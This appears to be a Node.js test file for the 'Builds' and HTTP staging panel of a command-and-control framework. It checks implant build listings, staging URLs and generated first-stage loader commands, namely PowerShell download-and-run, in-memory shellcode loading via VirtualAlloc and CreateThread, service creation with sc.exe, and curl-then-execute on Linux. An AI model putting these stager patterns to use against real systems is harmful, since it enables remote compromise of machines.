'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const BuildsUI = require('../dist/builds.js');

function deferred() {
  let resolve, reject;
  const promise = new Promise((res, rej) => { resolve = res; reject = rej; });
  return { promise, resolve, reject };
}
async function settle() {
  for (let index = 0; index < 20; index++) await Promise.resolve();
  await new Promise(resolve => setImmediate(resolve));
}
function decode(value) {
  return String(value).replace(/&quot;/g, '"').replace(/&#39;/g, "'").replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&amp;/g, '&');
}
class FakeClassList {
  constructor(owner) { this.owner = owner; this.values = new Set(); }
  contains(name) { return this.values.has(name); }
  add(...names) { names.forEach(name => this.values.add(name)); this.owner.document.notify(); }
  remove(...names) { names.forEach(name => this.values.delete(name)); this.owner.document.notify(); }
}
class FakeElement {
  constructor(tag, document) {
    this.tagName = tag.toUpperCase(); this.document = document; this.id = ''; this.name = '';
    this.type = tag === 'button' ? 'button' : 'text'; this.checked = false; this.disabled = false;
    this.hidden = false; this.dataset = {}; this.attributes = {}; this.listeners = {};
    this.childNodes = []; this.parentNode = null; this.isConnected = true; this._textContent = ''; this._innerHTML = '';
    this.classList = new FakeClassList(this);
  }
  addEventListener(type, listener) { this.listeners[type] = listener; }
  setAttribute(name, value) {
    this.attributes[name] = String(value);
    if (name === 'disabled') this.disabled = true;
    if (name === 'aria-busy') this.ariaBusy = String(value);
  }
  getAttribute(name) { return this.attributes[name]; }
  appendChild(child) { child.parentNode = this; this.childNodes.push(child); }
  set textContent(value) { this._textContent = String(value); this.childNodes = []; this._innerHTML = ''; }
  get textContent() { return this._textContent + this.childNodes.map(child => child.textContent).join(''); }
  set innerHTML(value) { this._innerHTML = String(value); this._textContent = ''; this.document.parseInto(this, this._innerHTML); }
  get innerHTML() { return this._innerHTML; }
  matches(selector) {
    if (selector.includes(',')) return selector.split(',').some(part => this.matches(part.trim()));
    if (selector === '.modal-body') return this.classList.contains('modal-body');
    if (selector === '[data-bld-action]') return this.dataset.bldAction !== undefined;
    if (selector === '[data-bld-stage-name]') return this.dataset.bldStageName !== undefined;
    let match = /^\[data-bld-action="([^"]+)"\]$/.exec(selector);
    if (match) return this.dataset.bldAction === match[1];
    match = /^\[data-bld-stage-name="([^"]+)"\]$/.exec(selector);
    if (match) return this.dataset.bldStageName === match[1];
    return false;
  }
  closest(selector) {
    let current = this;
    while (current) { if (current.matches(selector)) return current; current = current.parentNode; }
    return null;
  }
  querySelectorAll(selector) {
    const matches = [];
    const visit = node => { for (const child of node.childNodes) { if (child.matches(selector)) matches.push(child); visit(child); } };
    visit(this);
    return matches;
  }
  querySelector(selector) { return this.querySelectorAll(selector)[0] || null; }
}
class FakeDocument {
  constructor() {
    this.ids = Object.create(null); this.observers = new Set();
    this.overlay = new FakeElement('div', this); this.overlay.id = 'modal-overlay'; this.overlay.classList.values.add('hidden');
    this.ids['modal-overlay'] = this.overlay;
  }
  notify() { for (const observer of [...this.observers]) observer.callback(); }
  getElementById(id) { return this.ids[id] || null; }
  disconnect(node) {
    node.isConnected = false;
    if (node.id && this.ids[node.id] === node) delete this.ids[node.id];
    for (const child of node.childNodes) this.disconnect(child);
  }
  install(markup) {
    if (this.root) this.disconnect(this.root);
    this.ids = Object.create(null); this.ids['modal-overlay'] = this.overlay;
    this.root = new FakeElement('div', this); this.root.classList.values.add('modal-body');
    this.parseInto(this.root, markup);
    this.overlay.classList.remove('hidden');
    return this.root;
  }
  parseInto(root, markup) {
    for (const child of root.childNodes) this.disconnect(child);
    root.childNodes = [];
    const stack = [root];
    const tokens = String(markup).match(/<\/?[a-zA-Z][^>]*>/g) || [];
    const voidTags = new Set(['input', 'br', 'hr', 'img', 'meta', 'link']);
    for (const token of tokens) {
      const match = /^<(\/)?([a-zA-Z0-9]+)([^>]*)>$/.exec(token);
      if (!match) continue;
      if (match[1]) { if (stack.length > 1) stack.pop(); continue; }
      const element = new FakeElement(match[2].toLowerCase(), this);
      for (const attribute of match[3].matchAll(/([:\w-]+)(?:="([^"]*)")?/g)) {
        const name = attribute[1], value = decode(attribute[2] || '');
        if (name === 'id') { element.id = value; this.ids[value] = element; }
        else if (name === 'name') element.name = value;
        else if (name === 'type') element.type = value;
        else if (name === 'checked') element.checked = true;
        else if (name === 'hidden') element.hidden = true;
        else if (name === 'disabled') element.disabled = true;
        else if (name === 'class') value.split(/\s+/).filter(Boolean).forEach(item => element.classList.values.add(item));
        else if (name.startsWith('data-')) {
          const key = name.slice(5).replace(/-([a-z])/g, (_, letter) => letter.toUpperCase());
          element.dataset[key] = value;
        } else element.attributes[name] = value;
      }
      stack[stack.length - 1].appendChild(element);
      if (!voidTags.has(element.tagName.toLowerCase())) stack.push(element);
    }
  }
}
function createHarness(t, app, clipboardImplementation = null) {
  const document = new FakeDocument();
  class FakeMutationObserver {
    constructor(callback) { this.callback = callback; }
    observe() { document.observers.add(this); }
    disconnect() { document.observers.delete(this); }
  }
  const toasts = [], copied = [], confirmations = [], listenerOpens = [];
  const keys = ['document', 'MutationObserver', 'openViewPanel', 'App', 'toast', 'uiConfirm', 'navigator', 'openListenersPanel'];
  const previous = new Map(keys.map(key => [key, Object.getOwnPropertyDescriptor(global, key)]));
  Object.assign(global, {
    document, MutationObserver: FakeMutationObserver, App: () => app,
    openViewPanel(_id, _title, markup) { return document.install(markup); },
    toast(type, message) { toasts.push({ type, message }); },
    uiConfirm(message, options) { confirmations.push({ message, options }); return Promise.resolve(true); },
    openListenersPanel() { listenerOpens.push(true); },
  });
  Object.defineProperty(global, 'navigator', { configurable: true, value: { clipboard: { writeText(text) { copied.push(text); return clipboardImplementation ? clipboardImplementation(text) : Promise.resolve(); } } } });
  t.after(() => {
    for (const key of keys) {
      const descriptor = previous.get(key);
      if (descriptor) Object.defineProperty(global, key, descriptor); else delete global[key];
    }
  });
  return {
    document, toasts, copied, confirmations, listenerOpens,
    page: () => document.getElementById('builds-page'),
    action(action, value) {
      const elements = this.page().querySelectorAll(`[data-bld-action="${action}"]`).filter(element => !value || Object.values(element.dataset).includes(value));
      assert.ok(elements[0], `missing action ${action} ${value || ''}`);
      return elements[0];
    },
    checkbox(name) {
      const element = this.page().querySelector(`[data-bld-stage-name="${name}"]`);
      assert.ok(element, `missing checkbox ${name}`);
      return element;
    },
    click(element) { this.page().listeners.click({ target: element }); },
    change(element, checked) { element.checked = checked; this.page().listeners.change({ target: element }); },
    hide() { document.overlay.classList.add('hidden'); },
  };
}
function build(name, staged = false, format = 'executable') {
  return { name, goos: 'windows', goarch: 'amd64', format, mode: 'session', c2Urls: [`https://c2.example/${name}`], staged, resourceId: staged ? 42 : 0 };
}

test('classic script order, main delegation, responsive styles, Generate guidance and Chinese are wired', () => {
  const index = fs.readFileSync(path.resolve(__dirname, '../dist/index.html'), 'utf8');
  assert.ok(index.indexOf('./i18n.js') < index.indexOf('./builds.js'));
  assert.ok(index.indexOf('./builds.js') < index.indexOf('./main.js'));
  const main = fs.readFileSync(path.resolve(__dirname, '../dist/main.js'), 'utf8');
  assert.match(main, /if \(view === 'builds'\) openBuildsPanel\(\)/);
  assert.match(main, /modal\.classList\.toggle\('builds-modal', id === '_builds'\)/);
  assert.match(main, /function openBuildsPanel\(\) \{\s*return window\.BuildsUI\.open\(\);\s*\}/);
  const source = fs.readFileSync(path.resolve(__dirname, '../dist/builds.js'), 'utf8');
  for (const rpc of ['GetBuildHistory', 'ListHTTPStaging', 'SetStagedBuilds', 'RegenerateBuild', 'DeleteBuild']) assert.match(source, new RegExp(`\\.${rpc}\\(`));
  assert.match(source, /Never paste a staging URL into Generate as an implant C2 endpoint/);
  assert.match(source, /First-stage download only/);
  assert.doesNotMatch(source, /\bfetch\s*\(|XMLHttpRequest|\.submit\s*\(|curl\s+--fail[^`]*\)\s*\(/);
  const css = fs.readFileSync(path.resolve(__dirname, '../dist/style.css'), 'utf8');
  assert.match(css, /\.modal\.builds-modal/); assert.match(css, /\.bld-stage-grid/); assert.match(css, /@media\(max-width:640px\)/);
  const generate = fs.readFileSync(path.resolve(__dirname, '../dist/generate.js'), 'utf8');
  assert.match(generate, /HTTP C2 build created\. Open Builds/); assert.match(generate, /data-gen-open-builds/);
  const i18n = fs.readFileSync(path.resolve(__dirname, '../dist/i18n.js'), 'utf8');
  for (const phrase of ['构建与 HTTP Staging', '全量替换', '应用空集合', '第一阶段载荷', '不是 C2 端点', '没有活动的 HTTP(S) 监听器', '生成的加载器命令', '生成的命令会下载此构建', '配置 HTTP Staging']) assert.ok(i18n.includes(phrase), phrase);
});

test('download names and OS/format-specific first-stage commands are actionable and shell-quoted', () => {
  const builds = BuildsUI.normalizeBuilds([build('zeta'), build('alpha'), build('alpha')]);
  assert.deepEqual(builds.map(item => item.name), ['alpha', 'zeta']);
  const cards = BuildsUI.normalizeStaging([{ name: 'alpha', resourceId: 42, urls: ['https://b/stage?id=42', 'https://a/stage?id=42', 'https://a/stage?id=42'] }]);
  assert.deepEqual(cards[0].urls, ['https://a/stage?id=42', 'https://b/stage?id=42']);
  assert.equal(BuildsUI.downloadName({ name: 'win implant', goos: 'windows', format: 'executable' }), 'win_implant.exe');
  assert.equal(BuildsUI.downloadName({ name: 'win', goos: 'windows', format: 'shared' }), 'win.dll');
  assert.equal(BuildsUI.downloadName({ name: 'nix', goos: 'linux', format: 'shared' }), 'nix.so');
  assert.equal(BuildsUI.downloadName({ name: 'mac', goos: 'darwin', format: 'shared' }), 'mac.dylib');
  assert.equal(BuildsUI.downloadName({ name: 'raw', goos: 'linux', format: 'shellcode' }), 'raw.bin');

  const windowsExe = BuildsUI.firstStageCommand('https://host/stage?id=42', { name: 'alpha', goos: 'windows', goarch: 'amd64', format: 'executable' });
  assert.equal(windowsExe.label, 'PowerShell: download and run');
  assert.match(windowsExe.text, /Invoke-WebRequest/); assert.match(windowsExe.text, /Start-Process/);
  assert.doesNotMatch(windowsExe.text, /curl /);

  const windowsShellcode = BuildsUI.firstStageCommand('https://host/stage?id=77', { name: 'raw', goos: 'windows', goarch: 'amd64', format: 'shellcode' });
  assert.match(windowsShellcode.label, /match process architecture/);
  assert.match(windowsShellcode.text, /SecurityProtocolType\]::Tls12/);
  assert.match(windowsShellcode.text, /DownloadData/);
  assert.doesNotMatch(windowsShellcode.text, /\$env:TEMP|ReadAllBytes/);
  for (const call of ['VirtualAlloc', 'CreateThread', 'WaitForSingleObject', 'Marshal']) assert.match(windowsShellcode.text, new RegExp(call));

  const windowsService = BuildsUI.firstStageCommand('https://host/stage?id=88', { name: 'svc', goos: 'windows', format: 'service' });
  assert.match(windowsService.text, /sc\.exe create/); assert.match(windowsService.text, /sc\.exe start/);

  const linuxExe = BuildsUI.firstStageCommand("https://host/stage?id=42&x='", { name: 'nix', goos: 'linux', format: 'executable' });
  assert.equal(linuxExe.label, 'sh: download, set executable, and run');
  assert.match(linuxExe.text, /curl --fail --location --output 'nix' 'https:\/\/host\/stage\?id=42&x='"'"''/);
  assert.match(linuxExe.text, /chmod \+x 'nix'/); assert.match(linuxExe.text, /'\.\/nix'/);
  assert.doesNotMatch(linuxExe.text, /Invoke-WebRequest/);

  const linuxShellcode = BuildsUI.firstStageCommand('https://host/raw', { name: 'raw', goos: 'linux', format: 'shellcode' });
  assert.equal(linuxShellcode.label, 'sh: download only; provide a compatible loader');
  assert.doesNotMatch(linuxShellcode.text, /chmod|Start-Process|VirtualAlloc/);
});

test('draft discard and apply submit exact replace-all sets including unselected builds', async t => {
  const applyCalls = [];
  let staged = new Set(['alpha']);
  const app = {
    GetBuildHistory: async () => [build('alpha', staged.has('alpha')), build('beta', staged.has('beta'))],
    ListHTTPStaging: async () => [...staged].map(name => ({ name, resourceId: 42, urls: [] })),
    SetStagedBuilds: async names => { applyCalls.push(names); staged = new Set(names); },
  };
  const h = createHarness(t, app);
  await BuildsUI.open();
  assert.equal(h.checkbox('alpha').checked, true); assert.equal(h.checkbox('beta').checked, false);
  assert.equal(h.document.getElementById('bld-apply').disabled, true);
  h.change(h.checkbox('beta'), true);
  assert.equal(h.document.getElementById('bld-dirty').hidden, false);
  assert.equal(h.document.getElementById('bld-apply').disabled, false);
  assert.deepEqual(applyCalls, []);
  h.click(h.action('discard'));
  assert.equal(h.checkbox('beta').checked, false);
  assert.equal(h.document.getElementById('bld-dirty').hidden, true);
  h.change(h.checkbox('beta'), true);
  h.click(h.action('apply'));
  await settle();
  assert.deepEqual(applyCalls, [['alpha', 'beta']]);
  h.change(h.checkbox('alpha'), false);
  h.click(h.action('apply'));
  await settle();
  assert.deepEqual(applyCalls, [['alpha', 'beta'], ['beta']]);
  assert.equal(h.checkbox('alpha').checked, false); assert.equal(h.checkbox('beta').checked, true);
});

test('empty draft is applied as an exact empty array and renders the empty active state', async t => {
  const applyCalls = [];
  let staged = new Set(['alpha', 'beta']);
  const app = {
    GetBuildHistory: async () => [build('alpha', staged.has('alpha')), build('beta', staged.has('beta'))],
    ListHTTPStaging: async () => [...staged].map(name => ({ name, resourceId: 42, urls: [`https://host/stage?id=${name === 'alpha' ? 42 : 43}`] })),
    SetStagedBuilds: async names => { applyCalls.push(names); staged = new Set(names); },
  };
  const h = createHarness(t, app);
  await BuildsUI.open();
  h.change(h.checkbox('alpha'), false); h.change(h.checkbox('beta'), false);
  assert.match(h.document.getElementById('bld-selection').textContent, /^0 of 2 selected$/);
  h.click(h.action('apply'));
  await settle();
  assert.deepEqual(applyCalls, [[]]);
  assert.match(h.document.getElementById('bld-staging-list').innerHTML, /No active staged builds/);
  assert.ok(h.toasts.some(item => item.message === 'Staging set cleared; no builds are staged'));
});

test('active cards expose ResourceID and URL copying, OS command copy, shellcode loader and listener prerequisite', async t => {
  const first = 'https://one.example:8443/stage?id=42';
  const second = 'http://two.example:8080/stage?id=42';
  const app = {
    GetBuildHistory: async () => [build('alpha', true), build('raw', true, 'shellcode'), build('waiting', true), build('broken', true)],
    ListHTTPStaging: async () => [
      { name: 'alpha', resourceId: 42, urls: [first, second] },
      { name: 'raw', resourceId: 77, urls: ['https://one.example:8443/stage?id=77'] },
      { name: 'waiting', resourceId: 99, urls: [] },
      { name: 'broken', resourceId: 0, urls: [], error: 'staged build "broken" has no ResourceID' },
    ],
  };
  const h = createHarness(t, app);
  await BuildsUI.open();
  const cards = h.document.getElementById('bld-staging-list').innerHTML;
  assert.match(cards, /ResourceID:<\/span> <code data-no-i18n>42<\/code>/);
  assert.match(cards, /ResourceID:<\/span> <code data-no-i18n>99<\/code>/);
  assert.match(cards, /Unavailable/);
  assert.match(cards, /staged build &quot;broken&quot; has no ResourceID/);
  assert.equal((cards.match(/data-bld-action="copy-resource-id"/g) || []).length, 3);
  assert.equal((cards.match(/No active HTTP\(S\) listener\./g) || []).length, 1);
  assert.match(cards, /No active HTTP\(S\) listener\./);
  assert.match(cards, /Start an HTTP or HTTPS listener in Listeners/);
  assert.match(cards, /PowerShell: download and run/);
  assert.match(cards, /Invoke-WebRequest/);
  assert.match(cards, /VirtualAlloc/);
  for (const url of [first, second]) {
    h.click(h.action('copy-url', url)); await settle();
    assert.ok(h.copied.includes(url));
  }
  h.click(h.action('copy-resource-id', '42')); await settle();
  assert.equal(h.copied.at(-1), '42');
  assert.equal(h.toasts.at(-1).message, 'ResourceID copied');
  h.click(h.action('copy-command', BuildsUI.firstStageCommand(second, build('alpha')).text)); await settle();
  const command = h.copied.at(-1);
  assert.match(command, /Invoke-WebRequest/);
  assert.match(command, /Start-Process/);
  assert.equal(h.toasts.at(-1).message, 'Command copied');
  h.click(h.action('open-listeners'));
  assert.equal(h.listenerOpens.length, 1);
});

test('build download and confirmed delete use exact names and refresh the real inventory', async t => {
  const downloads = [], deleted = [];
  let exists = true;
  const app = {
    GetBuildHistory: async () => exists ? [build('alpha')] : [],
    ListHTTPStaging: async () => [],
    RegenerateBuild: async name => { downloads.push(name); return { path: `/tmp/${name}.exe`, bytes: 123 }; },
    DeleteBuild: async name => { deleted.push(name); exists = false; },
  };
  const h = createHarness(t, app);
  await BuildsUI.open();
  h.click(h.action('download', 'alpha')); await settle();
  assert.deepEqual(downloads, ['alpha']);
  assert.ok(h.toasts.some(item => item.message === 'Saved to /tmp/alpha.exe'));
  h.click(h.action('delete', 'alpha')); await settle();
  assert.deepEqual(deleted, ['alpha']);
  assert.equal(h.confirmations.length, 1);
  assert.match(h.document.getElementById('bld-build-list').innerHTML, /No builds yet/);
});

test('empty inventory and independent load failures expose explicit retry states', async t => {
  const empty = createHarness(t, { GetBuildHistory: async () => [], ListHTTPStaging: async () => [] });
  await BuildsUI.open();
  assert.match(empty.document.getElementById('bld-build-list').innerHTML, /No builds yet/);
  assert.match(empty.document.getElementById('bld-staging-list').innerHTML, /No active staged builds/);
  empty.hide();
  const failed = createHarness(t, { GetBuildHistory: async () => { throw new Error('inventory unavailable'); }, ListHTTPStaging: async () => { throw new Error('jobs unavailable'); } });
  await BuildsUI.open();
  assert.match(failed.document.getElementById('bld-build-list').innerHTML, /Unable to load builds/);
  assert.match(failed.document.getElementById('bld-build-list').innerHTML, /inventory unavailable/);
  assert.match(failed.document.getElementById('bld-staging-list').innerHTML, /Unable to load HTTP staging/);
  assert.match(failed.document.getElementById('bld-staging-list').innerHTML, /jobs unavailable/);
});

for (const action of ['refresh', 'apply']) {
  for (const order of ['builds-first', 'staging-first']) {
    test(`${action} coordinates ${order} responses into final table, guidance and command filenames`, async t => {
      const nextBuilds = deferred(), nextStaging = deferred();
      const finalBuilds = [build('alpha', true), build('raw', true, 'shellcode')];
      const finalStaging = [
        { name: 'alpha', resourceId: 42, urls: ['https://host/stage?id=42'] },
        { name: 'raw', resourceId: 77, urls: ['https://host/stage?id=77'] },
      ];
      let next = false;
      const staged = new Set(['raw']);
      const applyCalls = [];
      const currentBuilds = () => [build('alpha', staged.has('alpha')), build('raw', staged.has('raw'), 'shellcode')];
      const currentStaging = () => [...staged].map(name => ({ name, resourceId: name === 'alpha' ? 42 : 77, urls: [`https://host/stage?id=${name === 'alpha' ? 42 : 77}`] }));
      const app = {
        GetBuildHistory: () => next ? nextBuilds.promise : Promise.resolve(currentBuilds()),
        ListHTTPStaging: () => next ? nextStaging.promise : Promise.resolve(currentStaging()),
        SetStagedBuilds: async names => { applyCalls.push(names); staged.clear(); names.forEach(name => staged.add(name)); },
      };
      const h = createHarness(t, app);
      await BuildsUI.open();
      next = true;
      if (action === 'apply') {
        h.change(h.checkbox('alpha'), true);
        h.click(h.action('apply'));
      } else h.click(h.action('refresh'));
      await settle();
      if (order === 'builds-first') {
        nextBuilds.resolve(finalBuilds); await settle();
        nextStaging.resolve(finalStaging);
      } else {
        nextStaging.resolve(finalStaging); await settle();
        nextBuilds.resolve(finalBuilds);
      }
      await settle();
      if (action === 'apply') assert.deepEqual(applyCalls, [['alpha', 'raw']]);
      const table = h.document.getElementById('bld-build-list').innerHTML;
      const cards = h.document.getElementById('bld-staging-list').innerHTML;
      assert.doesNotMatch(table, /Checking…/);
      assert.equal((table.match(/URL ready/g) || []).length, 2);
      assert.match(cards, /data-no-i18n>executable<\/span>/);
      assert.match(cards, /data-no-i18n>shellcode<\/span>/);
      assert.match(cards, /<strong>Executable:<\/strong>/);
      assert.match(cards, /<strong>Shellcode:<\/strong>/);
      assert.match(cards, /&#39;alpha\.exe&#39;/);
      assert.match(cards, /System\.Net\.WebClient\)\.DownloadData/);
      assert.match(cards, /VirtualAlloc/);
      assert.doesNotMatch(cards, /&#39;raw\.bin&#39;/);
      assert.doesNotMatch(cards, /<strong>Other formats:<\/strong>/);
    });
  }
}

test('staging RPC failure wins over listener guidance and preserves Retry actions', async t => {
  const app = {
    GetBuildHistory: async () => [build('alpha', true)],
    ListHTTPStaging: async () => { throw new Error('jobs unavailable'); },
  };
  const h = createHarness(t, app);
  await BuildsUI.open();
  const table = h.document.getElementById('bld-build-list').innerHTML;
  const staging = h.document.getElementById('bld-staging-list').innerHTML;
  assert.match(table, /Staging unavailable/);
  assert.doesNotMatch(table, /Listener required/);
  assert.match(staging, /Unable to load HTTP staging/);
  assert.match(staging, /jobs unavailable/);
  assert.match(staging, />Retry<\/button>/);
  assert.match(h.document.getElementById('bld-build-list').innerHTML, /Staging unavailable/);
});

test('late inventory cannot cross close or reopen boundaries', async t => {
  const oldBuilds = deferred(), oldStaging = deferred();
  let first = true;
  const app = {
    GetBuildHistory: () => first ? oldBuilds.promise : Promise.resolve([build('new', true)]),
    ListHTTPStaging: () => first ? oldStaging.promise : Promise.resolve([{ name: 'new', resourceId: 8, urls: ['https://new/stage?id=8'] }]),
  };
  const h = createHarness(t, app);
  const opening = BuildsUI.open();
  await settle();
  h.hide();
  first = false;
  await BuildsUI.open();
  assert.match(h.document.getElementById('bld-build-list').innerHTML, /new/);
  oldBuilds.resolve([build('old', true)]); oldStaging.resolve([{ name: 'old', resourceId: 1, urls: ['https://old/stage?id=1'] }]);
  await opening; await settle();
  assert.doesNotMatch(h.document.getElementById('bld-build-list').innerHTML, /old/);
  assert.match(h.document.getElementById('bld-staging-list').innerHTML, /https:\/\/new\/stage\?id=8/);
});

test('a newer refresh wins over late inventory and staging responses', async t => {
  const firstBuilds = deferred(), firstStaging = deferred(), secondBuilds = deferred(), secondStaging = deferred();
  let refresh = 0;
  const app = {
    GetBuildHistory: () => refresh === 0 ? Promise.resolve([build('initial')]) : refresh === 1 ? firstBuilds.promise : secondBuilds.promise,
    ListHTTPStaging: () => refresh === 0 ? Promise.resolve([]) : refresh === 1 ? firstStaging.promise : secondStaging.promise,
  };
  const h = createHarness(t, app);
  await BuildsUI.open();
  refresh = 1; h.click(h.action('refresh'));
  refresh = 2; h.click(h.action('refresh'));
  secondBuilds.resolve([build('newest')]); secondStaging.resolve([{ name: 'newest', resourceId: 10, urls: [] }]);
  await settle();
  assert.match(h.document.getElementById('bld-build-list').innerHTML, /newest/);
  firstBuilds.resolve([build('stale')]); firstStaging.resolve([{ name: 'stale', resourceId: 1, urls: [] }]);
  await settle();
  assert.doesNotMatch(h.document.getElementById('bld-build-list').innerHTML, /stale/);
  assert.match(h.document.getElementById('bld-build-list').innerHTML, /newest/);
});

test('selection edits made during refresh are preserved against the newly read server set', async t => {
  const nextBuilds = deferred(), nextStaging = deferred();
  let refreshing = false;
  const app = {
    GetBuildHistory: () => refreshing ? nextBuilds.promise : Promise.resolve([build('alpha', true), build('beta', false)]),
    ListHTTPStaging: () => refreshing ? nextStaging.promise : Promise.resolve([{ name: 'alpha', resourceId: 42, urls: [] }]),
  };
  const h = createHarness(t, app);
  await BuildsUI.open();
  refreshing = true; h.click(h.action('refresh'));
  h.change(h.checkbox('beta'), true);
  nextBuilds.resolve([build('alpha', false), build('beta', false)]); nextStaging.resolve([]);
  await settle();
  assert.equal(h.checkbox('alpha').checked, true);
  assert.equal(h.checkbox('beta').checked, true);
  assert.equal(h.document.getElementById('bld-dirty').hidden, false);
});

test('late apply and clipboard completions have no side effects after close or reopen', async t => {
  const applying = deferred(), clipboard = deferred();
  let staged = new Set();
  const app = {
    GetBuildHistory: async () => [build('alpha', staged.has('alpha'))],
    ListHTTPStaging: async () => [...staged].map(name => ({ name, resourceId: 42, urls: ['https://host/stage?id=42'] })),
    SetStagedBuilds: names => { staged = new Set(names); return applying.promise; },
  };
  const h = createHarness(t, app, () => clipboard.promise);
  await BuildsUI.open();
  h.change(h.checkbox('alpha'), true);
  h.click(h.action('apply'));
  await settle();
  h.hide();
  const callsBefore = h.toasts.length;
  applying.resolve(); await settle();
  assert.equal(h.toasts.length, callsBefore);
  staged = new Set(['alpha']);
  await BuildsUI.open();
  h.click(h.action('copy-url', 'https://host/stage?id=42'));
  h.hide();
  clipboard.resolve(); await settle();
  assert.equal(h.toasts.some(item => item.message === 'Staging URL copied'), false);
});
